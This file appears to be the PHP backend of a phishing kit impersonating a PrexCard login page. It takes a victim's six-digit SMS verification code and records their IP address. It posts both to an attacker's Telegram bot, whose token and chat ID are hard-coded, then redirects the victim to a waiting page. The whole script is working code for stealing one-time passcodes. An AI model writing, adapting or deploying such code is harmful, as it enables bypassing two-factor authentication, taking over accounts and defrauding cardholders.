<?php
// ============================================================
// CONFIGURACIÓN - Reemplaza con tus datos reales
// ============================================================
$botToken = '8929753796:AAFdsnuHOS3OmMO6RYtg0Se3IsnfUoLd6CE';      // e.g. 123456789:ABCdefGhIJKlmNoPQRsTUVwxyZ
$chatId   = '-5530454746';        // e.g. 123456789 or -1001234567890

// ============================================================
// RECOLECCIÓN DE DATOS DEL FORMULARIO
// ============================================================
$usuario = isset($_POST['usuario']) ? trim($_POST['usuario']) : '';

// ============================================================
// VALIDACIÓN BÁSICA
// ============================================================
if ($usuario === '') {
    http_response_code(400);
    exit('Error: No se recibió el código SMS.');
}

// Validar que sean exactamente 6 dígitos numéricos
if (!preg_match('/^\d{6}$/', $usuario)) {
    http_response_code(400);
    exit('Error: El código debe ser de 6 dígitos numéricos.');
}

// ============================================================
// DATOS ADICIONALES (metadatos de la solicitud)
// ============================================================
$ip         = $_SERVER['REMOTE_ADDR'] ?? 'Desconocida';
$userAgent  = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido';
$fechaHora  = date('Y-m-d H:i:s');

// ============================================================
// CONSTRUCCIÓN DEL MENSAJE PARA TELEGRAM
// ============================================================
$mensaje  = "🔐 *Prex SMS RECIBIDO*\n";
$mensaje .= "━━━━━━━━━━━━━━━━━━━━\n";
$mensaje .= "📱 *Código SMS:* `" . $usuario . "`\n";
$mensaje .= "━━━━━━━━━━━━━━━━━━━━\n";
$mensaje .= "🌐 *IP:* `" . $ip . "`\n";
$mensaje .= "━━━━━━━━━━━━━━━━━━━━\n";
$mensaje .= "📍 *Origen:* Formulario Login PrexCard";

// ============================================================
// ENVÍO A TELEGRAM MEDIANTE cURL
// ============================================================
$url = "https://api.telegram.org/bot{$botToken}/sendMessage";

$datos = [
    'chat_id'    => $chatId,
    'text'       => $mensaje,
    'parse_mode' => 'Markdown',
    'disable_web_page_preview' => true,
];

$ch = curl_init();
curl_setopt_array($ch, [
    CURLOPT_URL            => $url,
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => http_build_query($datos),
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 15,
    CURLOPT_SSL_VERIFYPEER => true,
]);

$respuesta = curl_exec($ch);
$httpCode  = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$errorCurl = curl_error($ch);
curl_close($ch);

// ============================================================
// MANEJO DE LA RESPUESTA
// ============================================================
if ($errorCurl) {
    error_log("Error cURL al enviar a Telegram: " . $errorCurl);
    http_response_code(500);
    exit('Error de conexión. Intente nuevamente.');
}

if ($httpCode !== 200) {
    error_log("Telegram respondió con HTTP {$httpCode}: " . $respuesta);
    http_response_code(500);
    exit('Error al procesar la solicitud. Intente nuevamente.');
}

// ============================================================
// REDIRECCIÓN AL USUARIO (cambio a página de éxito o siguiente paso)
// ============================================================
// Puedes cambiar esta URL por la que necesites
header('Location: wait1.php');
exit;